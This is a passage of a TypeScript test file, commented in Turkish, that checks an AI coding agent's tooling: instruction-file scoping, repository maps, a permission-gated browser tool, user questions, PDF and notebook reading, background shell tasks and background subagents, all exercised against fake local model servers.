  assert.deepEqual(await scoped('CLAUDE.md'), [], "kökteki talimat zaten prompt'ta");
  assert.deepEqual(await scopedInstructions(repo, path.join(tmp, 'dis.ts'), rules), [], 'proje dışı');

  // Kırpılmış eski araç sonucunda da talimat kalır.
  const kept = modelView([
    { role: 'user', content: 'x' },
    { role: 'tool', toolCallId: 't1', content: 'uzun çıktı', trimmed: true, rules: { files: ['a'], text: 'KURAL' } },
  ]);
  assert.equal(kept.at(-1)!.content, '[Old tool output removed to save context. Run the tool again if you need it.]\n\nKURAL');

  // Uçtan uca: ikinci okumada tekrar eklenmez, eşleşmeyen dosyada eklenmez.
  const reqs: any[] = [];
  const steps = [
    ['read_file', 'src/ui/b.ts'],
    ['read_file', 'src/ui/b.ts'],
    ['read_file', 'docs/x.md'],
    ['read_file', 'src/a.ts'],
  ];
  const srv = http
    .createServer((req, res) => {
      let body = '';
      req.on('data', c => (body += c));
      req.on('end', () => {
        const j = JSON.parse(body),
          step = steps[reqs.length];
        reqs.push(j);
        if (step)
          return sse(res, { tool_calls: [{ index: 0, id: 'r' + reqs.length, function: { name: step[0], arguments: JSON.stringify({ path: step[1] }) } }] });
        return sse(res, { content: 'bitti' });
      });
    })
    .listen(0);
  await new Promise(r => srv.once('listening', r));
  const tr = await runAgent({
    chat: newChat(repo),
    llm: { kind: 'openai', url: `http://127.0.0.1:${(srv.address() as any).port}/v1/chat/completions`, model: 'fake', maxTokens: 512 },
    ctx: 32_000,
    shell: 'bash',
    maxTurns: 8,
    timeoutSec: 10,
    transcript: [],
    userMessage: { role: 'user', content: 'oku' },
    signal: sig,
    emit: () => {},
    ask: async () => ({ allow: true }),
    getMode: () => 'default',
    setMode: () => {},
    describeError: e => String(e),
    hooks: [],
    sessionId: 's',
  });
  srv.close();
  const sys = reqs[0].messages[0].content as string;
  assert.ok(
    sys.includes('## .claude/rules/genel.md\nGENEL KURAL') &&
      sys.includes('## .sagentrules/eski.md\nESKİ KURAL') &&
      !sys.includes('TS KURALI') &&
      !sys.includes('SRC TALİMAT'),
    "yalnız koşulsuz kurallar prompt'ta",
  );
  const lastTool = (i: number) => String(reqs[i].messages.at(-1).content);
  assert.ok(
    lastTool(1).includes('# Instructions for src/ui/b.ts') &&
      lastTool(1).includes('## .claude/rules/dil/ts.md\nTS KURALI') &&
      lastTool(1).includes('## src/CLAUDE.md\nSRC TALİMAT') &&
      lastTool(1).includes('UI TALİMAT'),
    lastTool(1),
  );
  assert.ok(!lastTool(2).includes('# Instructions'), 'ikinci okumada tekrar yok');
  assert.ok(!lastTool(3).includes('# Instructions'), 'eşleşmeyen dosya');
  assert.ok(!lastTool(4).includes('# Instructions'), 'src/a.ts kuralları zaten yüklü');
  assert.ok(
    reqs[4].messages.some((m: any) => m.role === 'tool' && String(m.content).includes('TS KURALI')),
    'sonraki isteklerde de görünür',
  );
  assert.deepEqual(
    tr.filter(m => m.rules).map(m => m.rules!.files),
    [['.claude/rules/dil/ts.md', 'src/CLAUDE.md', 'src/ui/AGENTS.md']],
  );
  fs.rmSync(tmp, { recursive: true, force: true });
}

// Repo haritası: dillere göre tanımlar, yerel olanlar puansız, başka dosyalarda anılanlar önce, bütçe.
{
  const names = (f: string, s: string) => definitions(f, s).map(d => `${d.line}:${d.name}${d.local ? '*' : ''}`);
  assert.deepEqual(
    names(
      'a.ts',
      [
        'export async function load(a: string): Promise<void> {',
        'const helper = (x: number) => x * 2;',
        'export class Store<T> extends Base {',
        '  async get(key: string): Promise<T> {',
        '  private cache(k: string) {',
        '  if (x) {',
        'export interface Opts {',
        'export const LIMIT = 5;',
        'function inner() {',
        '  describe("x", () => {',
        'export default function App() {',
      ].join('\n'),
    ),
    ['1:load', '2:helper*', '3:Store', '4:get', '5:cache*', '7:Opts', '8:LIMIT', '9:inner*', '11:App'],
  );
  assert.equal(
    definitions('a.ts', 'export const add = (a: number, b: number) => a + b;')[0].text,
    'export const add = (a: number, b: number) =>',
    'gövdesiz imza',
  );
  assert.equal(definitions('a.ts', 'export interface Opts {')[0].text, 'export interface Opts');
  assert.deepEqual(names('m.py', 'class Repo:\n    def save(self, x):\n    def _tmp(self):\nasync def main():\n        def deep():'), [
    '1:Repo',
    '2:save',
    '3:_tmp*',
    '4:main',
  ]);
  assert.deepEqual(names('m.go', 'package x\nfunc (s *Server) Start(ctx context.Context) error {\ntype Server struct {\nfunc helper() {'), [
    '2:Start',
    '3:Server',
    '4:helper',
  ]);
  assert.deepEqual(names('m.rs', 'pub struct Db {\nimpl Display for Db {\n    pub async fn query(&self) -> R {\nfn main() {'), [
    '1:Db',
    '2:Db',
    '3:query',
    '4:main',
  ]);
  assert.deepEqual(names('M.java', 'public class Main {\n    public static void main(String[] args) {\n        return foo(x);\n    private int count() {'), [
    '1:Main',
    '2:main',
    '4:count',
  ]);
  assert.deepEqual(names('m.c', 'struct node {\nstatic int parse(const char *s) {\nint proto(int x);\n    return x(1);\nenum class Color {'), [
    '1:node',
    '2:parse',
    '5:Color',
  ]);
  assert.deepEqual(names('x.txt', 'function a() {'), [], 'bilinmeyen dil');

  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'map-'));
  assert.equal(await repoMap(tmp, 4000), '', 'kaynak yoksa boş');
  fs.writeFileSync(path.join(tmp, 'core.ts'), 'export function parseConfig(s: string) {\n  return s;\n}\nconst localThing = () => 1;\n');
  fs.writeFileSync(path.join(tmp, 'util.ts'), 'export function rarelyUsed() {\n}\n');
  for (const f of ['a', 'b', 'c'])
    fs.writeFileSync(path.join(tmp, `${f}.ts`), `import { parseConfig } from './core';\nexport function use_${f}() { return parseConfig('x'); }\n`);
  fs.writeFileSync(path.join(tmp, 'd.ts'), `import { rarelyUsed } from './util';\nrarelyUsed();\n`);
  fs.writeFileSync(path.join(tmp, 'big.bin.ts'), Buffer.from([0, 1, 2, 3]));
  const map = await repoMap(tmp, 4000);
  const order = [...map.matchAll(/^(\S+\.ts)$/gm)].map(m => m[1]);
  assert.deepEqual(order.slice(0, 2), ['core.ts', 'util.ts'], map);
  assert.ok(map.includes('core.ts\n  1: export function parseConfig(s: string)\n  4: const localThing = () =>'), map);
  assert.ok(!map.includes('big.bin.ts') && !map.includes('more source files'), 'ikili dosya atlanır, hepsi sığdı');
  const small = await repoMap(tmp, 360);
  assert.ok(small.includes('core.ts') && !small.includes('util.ts') && /\((\d+) more source files not shown/.test(small) && small.length <= 360, small);

  // Uçtan uca: ayarla prompt'a girer, 0 ise girmez.
  const sysOf = async (tokens: number) => {
    let sys = '';
    const srv = http
      .createServer((req, res) => {
        let body = '';
        req.on('data', c => (body += c));
        req.on('end', () => {
          sys = JSON.parse(body).messages[0].content;
          sse(res, { content: 'tamam' });
        });
      })
      .listen(0);
    await new Promise(r => srv.once('listening', r));
    await runAgent({
      chat: newChat(tmp),
      llm: { kind: 'openai', url: `http://127.0.0.1:${(srv.address() as any).port}/v1/chat/completions`, model: 'fake', maxTokens: 512 },
      ctx: 32_000,
      shell: 'bash',
      maxTurns: 2,
      timeoutSec: 10,
      transcript: [],
      userMessage: { role: 'user', content: 'selam' },
      signal: sig,
      emit: () => {},
      ask: async () => ({ allow: true }),
      getMode: () => 'default',
      setMode: () => {},
      describeError: e => String(e),
      hooks: [],
      sessionId: 's',
      repoMapTokens: tokens,
    });
    srv.close();
    return sys;
  };
  assert.ok((await sysOf(1024)).includes('# Repository map\n') && (await sysOf(1024)).includes('export function parseConfig'));
  assert.ok(!(await sysOf(0)).includes('# Repository map'));
  fs.rmSync(tmp, { recursive: true, force: true });
}

// browser aracı: bayrakla sunulur (ekran görüntüsü yalnız vision), yerel olmayan sitede izin sorar, görsel sonuç modele gider.
{
  const names = (d: ReturnType<typeof toolDefs>) => d.map(t => t.name);
  assert.ok(!names(toolDefs('bash', 'default', 10)).includes('browser'));
  const actions = (b: 'text' | 'vision') => {
    const d = toolDefs('bash', 'default', 10, false, false, undefined, b).find(t => t.name === 'browser')!;
    return { enum: (d.parameters as any).properties.action.enum as string[], desc: d.description };
  };
  assert.ok(!actions('text').enum.includes('screenshot') && !actions('text').desc.includes('screenshot') && !actions('text').desc.includes('{screenshot}'));
  assert.ok(actions('vision').enum.includes('screenshot') && actions('vision').desc.includes('- screenshot:'));
  assert.ok(!names(toolDefs('bash', 'plan', 10, false, false, undefined, 'vision')).includes('browser'), 'plan modunda yok');
  const calls: string[] = [],
    asks: string[] = [];
  const IMG = 'data:image/jpeg;base64,QUJD';
  const bctx = {
    chat: newChat(os.tmpdir()),
    shell: 'bash' as const,
    timeoutSec: 10,
    signal: sig,
    resultCap: 10_000,
    setMode: () => {},
    permit: async (a: any) => {
      asks.push(a.key);
      return { allow: true };
    },
    browser: {
      vision: true,
      run: async (a: any) => {
        calls.push(a.action + (a.url ? ' ' + a.url : ''));
        return a.action === 'screenshot' ? { text: 'shot', image: IMG } : { text: 'URL: x' };
      },
    },
  };
  const defs = toolDefs('bash', 'default', 10, false, false, undefined, 'vision');
  const tool = (args: Record<string, unknown>, ctx: any = bctx) => runTool({ id: 'b', name: 'browser', args }, ctx, defs);
  await tool({ action: 'open', url: 'http://localhost:5173/x' });
  await tool({ action: 'open', url: 'http://127.0.0.1:3000' });
  assert.deepEqual(asks, [], 'yerel adreste izin yok');
  await tool({ action: 'open', url: 'https://example.com/a' });
  assert.deepEqual(asks, ['fetch:example.com']);
  assert.match((await tool({ action: 'open', url: 'file:///C:/x' })).content, /Only http and https/);
  assert.deepEqual((await tool({ action: 'screenshot' })).images, [IMG]);
  assert.deepEqual(calls, ['open http://localhost:5173/x', 'open http://127.0.0.1:3000', 'open https://example.com/a', 'screenshot']);
  assert.match((await tool({ action: 'snapshot' }, { ...bctx, browser: undefined })).content, /not available/);
  // Canlı önizleme: çalışma alanındaki dosya mutlak yolla geçer, izin sorulmaz; olmayan ya da dışarıdaki dosya hata.
  const pdir = fs.mkdtempSync(path.join(os.tmpdir(), 'prev-'));
  fs.writeFileSync(path.join(pdir, 'sim.html'), '<canvas></canvas>');
  const seen: any[] = [];
  const pctx = {
    ...bctx,
    chat: newChat(pdir),
    browser: {
      vision: false,
      run: async (a: any) => {
        seen.push(a);
        return { text: 'URL: x' };
      },
    },
  };
  assert.ok(!(await tool({ action: 'open', path: 'sim.html' }, pctx)).content.startsWith('Error'));
  assert.equal(seen[0].path, path.join(pdir, 'sim.html'));
  assert.equal(seen[0].url, undefined);
  assert.match((await tool({ action: 'open', path: 'yok.html' }, pctx)).content, /does not exist/);
  assert.match((await tool({ action: 'open', path: path.join(os.tmpdir(), 'x.html') }, pctx)).content, /outside the workspace/);
  assert.equal(seen.length, 1);
  assert.deepEqual(asks, ['fetch:example.com'], 'önizlemede izin sorulmaz');
  fs.rmSync(pdir, { recursive: true, force: true });

  // Sağlayıcı eşlemesi: OpenAI/Ollama'da görseller son araç sonucundan sonra kullanıcı mesajı; Anthropic'te tool_result içinde.
  const tc = (id: string) => ({ id, name: 'browser', args: { action: 'screenshot' } });
  const msgs: Message[] = [
    { role: 'user', content: 'bak' },
    { role: 'assistant', content: '', toolCalls: [tc('1'), tc('2')] },
    { role: 'tool', toolCallId: '1', name: 'browser', content: 'shot', images: [IMG] },
    { role: 'tool', toolCallId: '2', name: 'browser', content: 'shot2' },
  ];
  const oa = toOpenAI('s', msgs) as any[];
  assert.deepEqual(
    oa.map(m => m.role),
    ['system', 'user', 'assistant', 'tool', 'tool', 'user'],
  );
  assert.deepEqual(oa[5].content[1], { type: 'image_url', image_url: { url: IMG } });
  const ol = toOllama('s', [...msgs, { role: 'user', content: 'devam' }]) as any[];
  assert.deepEqual(
    ol.map(m => m.role),
    ['system', 'user', 'assistant', 'tool', 'tool', 'user', 'user'],
  );
  assert.deepEqual(ol[5].images, ['QUJD']);
  const an = toAnthropic(msgs);
  assert.deepEqual(an[2].content[0].content[1], { type: 'image', source: { type: 'base64', media_type: 'image/jpeg', data: 'QUJD' } });
  assert.equal(an[2].content[1].content, 'shot2');
  // Bağlamda yalnız son ekran görüntüsü kalır.
  const mv = modelView([
    ...msgs,
    { role: 'assistant', content: '', toolCalls: [tc('3')] },
    { role: 'tool', toolCallId: '3', name: 'browser', content: 'shot3', images: [IMG] },
  ]);
  assert.deepEqual(
    mv.map(m => m.images?.length ?? 0),
    [0, 0, 0, 0, 0, 1],
  );
  assert.match(mv[2].content, /older screenshot omitted/);

  // Uçtan uca: araç görseli bir sonraki istekte modele gider.
  const breqs: any[] = [];
  const bsrv = http
    .createServer((req, res) => {
      let body = '';
      req.on('data', c => (body += c));
      req.on('end', () => {
        const j = JSON.parse(body);
        breqs.push(j);
        if (j.messages.length === 2)
          return sse(res, { tool_calls: [{ index: 0, id: 'c1', function: { name: 'browser', arguments: '{"action":"screenshot"}' } }] });
        return sse(res, { content: 'gördüm' });
      });
    })
    .listen(0);
  await new Promise(r => bsrv.once('listening', r));
  const out = await runAgent({
    chat: newChat(os.tmpdir()),
    llm: { kind: 'openai', url: `http://127.0.0.1:${(bsrv.address() as any).port}/v1/chat/completions`, model: 'fake', maxTokens: 512 },
    ctx: 32_000,
    shell: 'bash',
    maxTurns: 5,
    timeoutSec: 10,
    transcript: [],
    userMessage: { role: 'user', content: 'ekrana bak' },
    signal: sig,
    emit: () => {},
    ask: async () => ({ allow: true }),
    getMode: () => 'default',
    setMode: () => {},
    describeError: e => String(e),
    hooks: [],
    sessionId: 's',
    browser: bctx.browser,
  });
  bsrv.close();
  assert.ok(
    breqs[0].tools.some((t: any) => t.function.name === 'browser'),
    'browser aracı sunuldu',
  );
  assert.deepEqual(out.find(m => m.role === 'tool')?.images, [IMG], 'görsel transkriptte');
  assert.deepEqual(breqs[1].messages.at(-1).content[1], { type: 'image_url', image_url: { url: IMG } }, 'görsel modele gitti');
}

// ask_user: bypass'ta da sorulur; küçük modellerin düz metin seçenekleri / metin olarak liste kabul edilir; cevap ve reddetme modele gider.
{
  assert.equal(autoAllowed('bypass', { kind: 'question', request: { tool: 'ask_user', title: '' } }, newChat(os.tmpdir())), false);
  assert.deepEqual(userQuestions(JSON.stringify([{ question: 'Hangi dil?', options: ['TS', { label: 'JS', description: 'düz' }], multi_select: true }])), [
    { question: 'Hangi dil?', header: undefined, options: [{ label: 'TS' }, { label: 'JS', description: 'düz' }], multiSelect: true },
  ]);
  assert.equal(userQuestions([{ question: 'Tek?', options: ['a'] }]), null, 'en az iki seçenek');
  assert.equal(userQuestions([]), null);
  let asked: any;
  const qctx = (d: any) => ({
    chat: newChat(os.tmpdir()),
    shell: 'bash' as const,
    timeoutSec: 10,
    signal: sig,
    resultCap: 10_000,
    permit: async (a: any) => {
      asked = a;
      return d;
    },
    setMode: () => {},
  });
  const defs = toolDefs('bash', 'plan', 10);
  assert.ok(
    defs.some(d => d.name === 'ask_user'),
    'plan modunda da var',
  );
  const args = {
    questions: [
      { question: 'Veritabanı?', header: 'DB', options: [{ label: 'SQLite' }, { label: 'Postgres' }] },
      { question: 'Test?', options: ['Var', 'Yok'] },
    ],
  };
  let r = await runTool({ id: 'q', name: 'ask_user', args }, qctx({ allow: true, answers: ['Postgres', 'kendi cevabım'] }), defs);
  assert.equal(asked.kind, 'question');
  assert.equal(asked.request.questions.length, 2);
  assert.equal(r.content, 'The user answered: "Veritabanı?" = "Postgres", "Test?" = "kendi cevabım". Continue with these answers in mind.');
  r = await runTool({ id: 'q', name: 'ask_user', args }, qctx({ allow: false }), defs);
  assert.match(r.content, /^The user did not answer\. Do not ask the same questions again/);
  r = await runTool({ id: 'q', name: 'ask_user', args: { questions: 'bozuk' } }, qctx({ allow: true }), defs);
  assert.ok(r.meta?.isError);
}

// read_file: PDF (sayfa aralığı), notebook (hücre + çıktı), görsel (vision); notebook_edit
{
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'media-'));
  // 12 sayfalık en küçük PDF, her sayfada "Sayfa N metni". Nesneler: 1 katalog, 2 sayfalar, 3 yazı tipi, sonra her sayfa için içerik + sayfa.
  const pageNo = (n: number) => 5 + 2 * (n - 1);
  const objs = [
    '<< /Type /Catalog /Pages 2 0 R >>',
    `<< /Type /Pages /Kids [${Array.from({ length: 12 }, (_, i) => `${pageNo(i + 1)} 0 R`).join(' ')}] /Count 12 >>`,
    '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>',
  ];
  for (let n = 1; n <= 12; n++) {
    const text = `BT /F1 12 Tf 72 720 Td (Sayfa ${n} metni) Tj ET`;
    objs.push(`<< /Length ${text.length} >>\nstream\n${text}\nendstream`);
    objs.push(`<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 3 0 R >> >> /Contents ${pageNo(n) - 1} 0 R >>`);
  }
  let pdf = '%PDF-1.4\n';
  const offs: number[] = [];
  objs.forEach((o, i) => {
    offs.push(pdf.length);
    pdf += `${i + 1} 0 obj\n${o}\nendobj\n`;
  });
  const xref = pdf.length;
  pdf += `xref\n0 ${objs.length + 1}\n0000000000 65535 f \n${offs.map(o => `${String(o).padStart(10, '0')} 00000 n \n`).join('')}trailer\n<< /Size ${objs.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  fs.writeFileSync(path.join(dir, 'k.pdf'), pdf, 'latin1');

  const mctx = (vision = false) => ({
    chat: newChat(dir),
    shell: 'bash' as const,
    timeoutSec: 10,
    signal: sig,
    resultCap: 10_000,
    permit: async () => ({ allow: true }),
    setMode: () => {},
    vision,
  });
  const defs = toolDefs('bash', 'default', 10);
  const ctx = mctx();
  const tool = (name: string, args: Record<string, unknown>, c: any = ctx) => runTool({ id: 'm', name, args }, c, defs);
  let r = await tool('read_file', { path: 'k.pdf' });
  assert.match(r.content, /--- Page 1 ---\nSayfa 1 metni/);
  assert.ok(r.content.includes('Sayfa 10 metni') && !r.content.includes('Sayfa 11 metni'), 'varsayılan ilk 10 sayfa');
  assert.match(r.content, /\[Showing pages 1-10 of 12\. Use pages="11-12" to read more\.\]/);
  assert.equal(r.meta?.summary, '10 sayfa / 12');
  r = await tool('read_file', { path: 'k.pdf', pages: '12' });
  assert.ok(r.content.includes('Sayfa 12 metni') && !r.content.includes('Showing'));
  assert.match((await tool('read_file', { path: 'k.pdf', pages: '5-3' })).content, /pages must look like/);
  fs.writeFileSync(path.join(dir, 'bozuk.pdf'), '%PDF-1.4 bozuk');
  assert.match((await tool('read_file', { path: 'bozuk.pdf' })).content, /^Error: Could not read the PDF/);

  const nb = {
    cells: [
      { cell_type: 'markdown', id: 'm1', metadata: {}, source: ['# Başlık\n', 'açıklama'] },
      {
        cell_type: 'code',
        id: 'c1',
        metadata: {},
        execution_count: 1,
        source: ['print(1+1)'],
        outputs: [
          { output_type: 'stream', name: 'stdout', text: ['2\n'] },
          { output_type: 'display_data', data: { 'image/png': 'iVBORw0KGgo=', 'text/plain': ['<Figure>'] } },
        ],
      },
    ],
    metadata: { language_info: { name: 'python' } },
    nbformat: 4,
    nbformat_minor: 5,
  };
  fs.writeFileSync(path.join(dir, 'n.ipynb'), JSON.stringify(nb, null, 1).replace(/\n/g, '\r\n') + '\r\n');
  r = await tool('read_file', { path: 'n.ipynb' });
  assert.ok(r.content.startsWith('Jupyter notebook (python), 2 cells.'));
  assert.ok(r.content.includes('<cell id="m1" type="markdown">\n# Başlık\naçıklama\n</cell>'));
  assert.ok(r.content.includes('<cell id="c1" type="code">\nprint(1+1)\n</cell>\n<outputs>\n2\n\n<Figure>\n</outputs>'), r.content);
  assert.equal(r.images, undefined, 'vision kapalı: çıktı görseli gönderilmez');
  assert.deepEqual((await tool('read_file', { path: 'n.ipynb' }, mctx(true))).images, ['data:image/png;base64,iVBORw0KGgo=']);

  assert.match((await tool('notebook_edit', { path: 'n.ipynb', cell_id: 'c1', new_source: 'x' }, mctx())).content, /must read n\.ipynb/, 'önce okunmalı');
  r = await tool('notebook_edit', { path: 'n.ipynb', cell_id: 'c1', new_source: 'print(2)\nprint(3)' });
  assert.equal(r.content, 'Replaced cell c1 in n.ipynb. It now has 2 cells.');
  let raw = fs.readFileSync(path.join(dir, 'n.ipynb'), 'utf8');
  assert.ok(raw.includes('\r\n "cells": [') && raw.endsWith('}\r\n'), 'girinti, CRLF ve son satır korunur');
  let saved = JSON.parse(raw);
  assert.deepEqual(saved.cells[1].source, ['print(2)\n', 'print(3)']);
  assert.deepEqual([saved.cells[1].outputs, saved.cells[1].execution_count], [[], null], 'çıktılar temizlenir');
  await tool('notebook_edit', { path: 'n.ipynb', cell_id: 'm1', new_source: 'import os', cell_type: 'code', edit_mode: 'insert' });
  await tool('notebook_edit', { path: 'n.ipynb', new_source: 'İlk', cell_type: 'markdown', edit_mode: 'insert' });
  saved = JSON.parse(fs.readFileSync(path.join(dir, 'n.ipynb'), 'utf8'));
  assert.deepEqual(
    saved.cells.map((c: any) => [c.cell_type, c.source.join('')]),
    [
      ['markdown', 'İlk'],
      ['markdown', '# Başlık\naçıklama'],
      ['code', 'import os'],
      ['code', 'print(2)\nprint(3)'],
    ],
  );
  assert.match(saved.cells[2].id, /^[0-9a-f]{8}$/, 'nbformat 4.5: yeni hücreye id');
  assert.deepEqual([saved.cells[2].outputs, saved.cells[0].outputs], [[], undefined]);
  r = await tool('notebook_edit', { path: 'n.ipynb', cell_id: 'm1', edit_mode: 'delete' });
  assert.equal(r.content, 'Deleted cell m1 in n.ipynb. It now has 3 cells.');
  assert.match(
    (await tool('notebook_edit', { path: 'n.ipynb', cell_id: 'yok', new_source: 'x' })).content,
    /Cell "yok" not found\. Cell ids: [0-9a-f]+, [0-9a-f]+, c1/,
  );
  assert.match((await tool('notebook_edit', { path: 'k.pdf', cell_id: 'x' })).content, /only edits \.ipynb/);
  assert.equal(ctx.chat.checkpoints.length, 0, 'checkpoint yoksa da çalışır');

  fs.writeFileSync(path.join(dir, 'g.png'), Buffer.from('89504e470d0a1a0a', 'hex'));
  r = await tool('read_file', { path: 'g.png' });
  assert.ok(r.meta?.isError && /image input is off/.test(r.content));
  r = await tool('read_file', { path: 'g.png' }, mctx(true));
  assert.deepEqual(r.images, ['data:image/png;base64,iVBORw0KGgo=']);
  assert.ok(!r.meta?.isError);
}

// bash_output bekleme (Await): çıktı eşleşene, süreç bitene ya da süre dolana kadar; ilk okumada görülmüş çıktı sayılmaz.
{
  const bctx = {
    chat: newChat(os.tmpdir()),
    shell: 'bash' as const,
    timeoutSec: 10,
    signal: sig,
    resultCap: 10_000,
    permit: async () => ({ allow: true }),
    setMode: () => {},
  };
  const defs = toolDefs('bash', 'default', 10);
  const tool = (name: string, args: Record<string, unknown>) => runTool({ id: 'x', name, args }, bctx, defs);
  const start = async (cmd: string) => /with id (bash_\d+)/.exec((await tool('bash', { command: cmd, run_in_background: true })).content)![1];
  assert.match(JSON.stringify(defs.find(d => d.name === 'bash_output')!.parameters), /default 10, max 600/);
  const srvId = await start(`node -e "setTimeout(() => console.log('Server ready on 3000'), 5000); setInterval(() => {}, 1000)"`);
  let t0 = Date.now();
  let r = await tool('bash_output', { id: srvId, wait_for: 'READY on \\d+', timeout: 20 });
  assert.match(r.content, /Matched \/READY on \\d\+\/\.[\s\S]*Server ready on 3000/, r.content);
  assert.ok(Date.now() - t0 < 6000, 'eşleşince hemen döner');
  assert.equal(r.meta?.summary, 'eşleşti');
  t0 = Date.now();
  r = await tool('bash_output', { id: srvId, wait_for: 'never', timeout: 1 });
  assert.match(r.content, /Still running after waiting 1s \(no match for \/never\/\)/);
  assert.ok(Date.now() - t0 >= 900 && r.meta?.summary === '1 sn doldu, çalışıyor');
  assert.match((await tool('bash_output', { id: srvId, wait_for: '(' })).content, /not a valid regular expression/);
  await tool('kill_shell', { id: srvId });
  const jobId = await start(`node -e "setTimeout(() => { console.log('bitti'); process.exit(3) }, 5000)"`);
  r = await tool('bash_output', { id: jobId, timeout: 20 });
  assert.match(r.content, /exited with code 3[\s\S]*bitti/, r.content);
  assert.equal(r.meta?.summary, 'bitti (kod 3)');
  assert.deepEqual(bctx.chat.finished, [], 'bash_output bitişi gösterdiyse ayrıca bildirilmez');
  // Kimse sormadan biten komut: sohbete bildirilir (onTaskDone), not okunmamış çıktıyı taşır; bir kez.
  let woke = 0;
  bctx.chat.onTaskDone = () => woke++;
  const quiet = await start(`node -e "setTimeout(() => { console.log('sessiz bitti'); process.exit(2) }, 3500)"`);
  const killed = await start(`node -e "setTimeout(() => {}, 3500)"`);
  await tool('kill_shell', { id: killed });
  for (let i = 0; i < 100 && !woke; i++) await new Promise(res => setTimeout(res, 100));
  assert.equal(woke, 1, 'bitince uyandırma');
  const notes = finishedNotes(bctx.chat, 10_000);
  assert.equal(notes.length, 1, 'durdurulan komut bildirilmez');
  assert.ok(
    notes[0].startsWith(`[Background task finished] Background command ${quiet} (\`node`) &&
      /\) exited with code 2\. Unread output:\n[\s\S]*sessiz bitti/.test(notes[0]),
    notes[0],
  );
  assert.deepEqual(finishedNotes(bctx.chat, 10_000), [], 'bir kez');
  bctx.chat.onTaskDone = undefined;
  // Arka plan alt ajanı (görev kaydı): bash_output bekler/raporu verir, kill_shell durdurur; durdurulan bildirilmez.
  const tchat = newChat(os.tmpdir());
  const tctx = { ...bctx, chat: tchat };
  const ttool = (name: string, args: Record<string, unknown>) => runTool({ id: 'x', name, args }, tctx, defs);
  let hung = false;
  const slow = startAgentTask(
    tchat,
    'Explore',
    'yavaş',
    s =>
      new Promise(res =>
        s.addEventListener('abort', () => {
          hung = true;
          res({ content: 'durdu' });
        }),
      ),
  );
  const fast = startAgentTask(tchat, 'general-purpose', 'hızlı', async () => {
    await new Promise(res => setTimeout(res, 300));
    return { content: 'RAPOR hızlı' };
  });
  assert.deepEqual(
    listTasks(tchat).map(t => [t.id, t.kind, t.label, t.running]),
    [
      [slow, 'agent', 'Explore: yavaş', true],
      [fast, 'agent', 'general-purpose: hızlı', true],
    ],
  );
  assert.match((await ttool('bash_output', { id: slow })).content, /^Status: running \(subagent Explore: yavaş\)\. Its report will be delivered/);
  r = await ttool('bash_output', { id: fast, timeout: 5 });
  assert.equal(r.content, 'Status: finished.\nRAPOR hızlı');
  assert.deepEqual(tchat.finished, [], 'bash_output raporu verdiyse bildirilmez');
  assert.match((await ttool('kill_shell', { id: slow })).content, /^Stopped agent_\d+\./);
  await new Promise(res => setTimeout(res, 50));
  assert.ok(hung && !tchat.finished.length && !stopTask(tchat, slow), 'durdurulan görev bildirilmez, kayıttan düşer');
  assert.match((await ttool('bash_output', { id: slow })).content, /No background task with id/);
  // Kapanış: killAllBackground döndüğünde torun süreç de ölmüş olmalı (Electron hemen çıkar, asenkron kill yetişmez).
  const first = (await tool('bash', { command: `node -e "console.log('PID ' + process.pid); setInterval(() => {}, 1000)"`, run_in_background: true })).content;
  const gcId = /with id (bash_\d+)/.exec(first)![1];
  const gcOut = /PID \d+/.test(first) ? first : (await tool('bash_output', { id: gcId, wait_for: 'PID \\d+', timeout: 20 })).content;
  const gcPid = Number(/PID (\d+)/.exec(gcOut)![1]);
  killAllBackground();
  assert.throws(() => process.kill(gcPid, 0), /ESRCH/, 'killAllBackground dönünce süreç ağacı ölmüş olmalı');
}

// Arka plan alt ajanı: ana ajan beklemeden sürer; rapor sonraki tur başında kullanıcı mesajı (auto: task) olarak gelir.
// Ana ajan önce biterse görev bitince sohbet uyandırılır (onTaskDone). Alt ajanın onay isteği görev adını ve kendi sinyalini taşır.
{
  const broot = fs.mkdtempSync(path.join(os.tmpdir(), 'sagent-bg-'));
  let n = 0;
  const bcall = (name: string, args: object) => ({ tool_calls: [{ index: 0, id: `b${++n}`, function: { name, arguments: JSON.stringify(args) } }] });
  const bsrv = http
    .createServer((req, res) => {
      let body = '';
      req.on('data', c => (body += c));
      req.on('end', () => {
        const j = JSON.parse(body);
        const sys: string = j.messages[0].content,
          last = j.messages.at(-1);
        if (sys.includes('# You are a subagent')) {
          if (last.role === 'user') return sse(res, bcall('write_file', { path: `${last.content}.txt`, content: 'x' }));
          return setTimeout(() => sse(res, { content: `REPORT ${j.messages[1].content}` }), 300);
        }
        if (last.content === 'bgo' || last.content === 'bg2')
          return sse(res, bcall('agent', { description: last.content, prompt: last.content, run_in_background: true }));
        if (last.role === 'tool' && /Started subagent/.test(last.content)) {
          return j.messages.some((m: any) => m.content === 'bg2')
            ? sse(res, { content: 'idle' })
            : sse(res, bcall('bash', { command: 'node -e "setTimeout(() => {}, 1500)"' }));
        }
        if (last.role === 'user' && last.content.startsWith('[Background task finished]')) return sse(res, { content: 'GOT IT' });
        return sse(res, { content: 'idle' });
      });
    })
    .listen(0);
  await new Promise(r => bsrv.once('listening', r));
  const url = `http://127.0.0.1:${(bsrv.address() as any).port}/v1/chat/completions`;
  const asked: { task?: string; signal?: AbortSignal }[] = [];
  const bchat = newChat(broot);
  const bopts = (content: string): RunOptions => ({
    chat: bchat,
    llm: { kind: 'openai', url, model: 'fake', maxTokens: 512 },
    ctx: 32_000,
    shell: 'bash',
    maxTurns: 10,
    timeoutSec: 10,
    transcript: [],
    userMessage: { id: content, role: 'user', content },
    signal: sig,
    emit: () => {},
    ask: async (req, signal) => {
      asked.push({ task: req.task, signal });
      return { allow: true };
    },
    getMode: () => 'default',
    setMode: () => {},
    describeError: e => String(e),
    hooks: [],
    sessionId: 's',
  });
  const t1 = await runAgent(bopts('bgo'));
  const started = t1.find(m => m.role === 'tool' && m.name === 'agent')!;
  const bid = /with id (agent_\d+)/.exec(started.content)![1];
  assert.match(started.content, /^Started subagent general-purpose in the background with id agent_\d+\. Its report will be delivered/);
  const note = t1.find(m => m.auto === 'task')!;
  assert.ok(note && note.role === 'user' && note.id, 'bitiş bildirimi kullanıcı mesajı olarak eklendi');
  assert.equal(note.content, `[Background task finished] Subagent ${bid} (general-purpose: bgo) finished. Its report:\nREPORT bgo`);
